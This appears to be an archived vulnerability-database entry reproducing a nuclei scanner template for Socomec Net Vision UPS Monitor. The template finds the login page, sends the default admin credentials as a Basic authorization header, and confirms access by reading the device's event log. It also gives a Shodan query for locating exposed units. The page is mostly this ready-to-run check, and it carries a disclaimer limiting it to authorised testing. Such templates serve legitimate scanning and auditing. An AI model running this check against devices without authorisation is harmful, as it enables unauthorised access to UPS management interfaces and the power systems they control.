---
title: 'net-vision-default-login: Net Vision UPS Monitor - Default Login'
cve: ''
severity: 高危
type: ''
vendor: socomec
product: Net Vision UPS Monitor
published: '2026-08-16'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/net-vision/net-vision-default-login.yaml
biupoc_url: https://poc.biu.life/ti/rc9l13gXPhes7pjCf4e43aMDImFABIUdEI_p-Wo6Ou0CehVHTLxOqhThhqOufso737ghcc2k6sE1JOnUy5c_S-pIUsUWstanA_g-g8fM4Q
references:
- https://scalelogic.freshdesk.com/support/solutions/articles/62000230977-how-to-configure-socomec-net-vision-ups-via-ethernet-smart-card-www-socomec-ch-
- https://www.manualslib.com/manual/1365707/Socomec-Net-Vision.html?page=20
- https://resources.seadan.com.au/resources/products/SOCNET-VISION7CARD/attachments/SOCNET-VISION7CARD_NET-VISION7CARD_datasheet_1.pdf
- https://docplayer.net/38547359-Net-vision-version-6-20.html
- https://kb.open-e.com/how-to-configure-socomec-(net-vision)-ups-via-ethernet-smart-card-(wwwsocomecch)_2841.html
- https://www.manualslib.com/manual/1365707/Socomec-Net-Vision.html?page=13
- https://manualzz.com/doc/7237443/socomec-net-vision-ups-network-integrator-user-guide
- https://cdn2.hubspot.net/hubfs/3450102/Knowledge%20Base%20Docs%20/AARTS_UPS_Setup_Socomec_20091130.pdf
- https://www.scribd.com/document/719327406/NET-VISION-8-QUICK-START-GUIDE-2023-01-552394A-EN
- https://iqrc.pl/templates/images/files/10701/1706029068-net-vision-8-installation-and-operating-manual-2023-01-552370a-en.pdf
---

# net-vision-default-login: Net Vision UPS Monitor - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/rc9l13gXPhes7pjCf4e43aMDImFABIUdEI_p-Wo6Ou0CehVHTLxOqhThhqOufso737ghcc2k6sE1JOnUy5c_S-pIUsUWstanA_g-g8fM4Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Net Vision UPS Monitor
- **收录日期**：2026-08-16
- **PoC 状态**：Public

## 描述

Net Vision UPS Monitor default credentials were detected.

## PoC

```yaml
id: net-vision-default-login

info:
  name: Net Vision UPS Monitor - Default Login
  author: Th3l0newolf
  severity: high
  description: |
    Net Vision UPS Monitor default credentials were detected.
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H
    cwe-id: CWE-798
  metadata:
    max-request: 2
    verified: true
    shodan-query: title:"Net Vision UPS"
    product: net-vision
    vendor: socomec
  tags: socomec,net-vision,ups,default-login

flow: http(1) && http(2)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: dsl
        dsl:
          - 'contains(body, "Net Vision UPS Monitor")'
          - 'contains_any(body, ".input_username", "Login</span>")'
        condition: and
        internal: true

  - method: GET
    path:
      - "{{BaseURL}}/PageAEventlog.asp"

    headers:
      Authorization: "Basic YWRtaW46cHVibGlj"

    redirects: true
    max-redirects: 2

    matchers-condition: and
    matchers:
      - type: dsl
        dsl:
          - 'contains_all(body, "USHA Events Log", "Events Log", "Event Level")'
        condition: and

      - type: status
        status:
          - 200
# digest: 490a0046304402204d011f020c2874e49ecbb686eb33b05122c6dd18155bf0bc2fa2d9649b6a5c6e022022ab9386aac1aaca17ddfa72ee1dc2319a719791fb3cfbd55b6f7d54d548a4b7:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_net-vision-default-login-net-vision-ups-monitor-default-login.yaml`](../../pocs/2026/2026_net-vision-default-login-net-vision-ups-monitor-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/net-vision/net-vision-default-login.yaml
- https://scalelogic.freshdesk.com/support/solutions/articles/62000230977-how-to-configure-socomec-net-vision-ups-via-ethernet-smart-card-www-socomec-ch-
- https://www.manualslib.com/manual/1365707/Socomec-Net-Vision.html?page=20
- https://resources.seadan.com.au/resources/products/SOCNET-VISION7CARD/attachments/SOCNET-VISION7CARD_NET-VISION7CARD_datasheet_1.pdf
- https://docplayer.net/38547359-Net-vision-version-6-20.html
- https://kb.open-e.com/how-to-configure-socomec-(net-vision)-ups-via-ethernet-smart-card-(wwwsocomecch)_2841.html
- https://www.manualslib.com/manual/1365707/Socomec-Net-Vision.html?page=13
- https://manualzz.com/doc/7237443/socomec-net-vision-ups-network-integrator-user-guide
- https://cdn2.hubspot.net/hubfs/3450102/Knowledge%20Base%20Docs%20/AARTS_UPS_Setup_Socomec_20091130.pdf
- https://www.scribd.com/document/719327406/NET-VISION-8-QUICK-START-GUIDE-2023-01-552394A-EN
- https://iqrc.pl/templates/images/files/10701/1706029068-net-vision-8-installation-and-operating-manual-2023-01-552370a-en.pdf
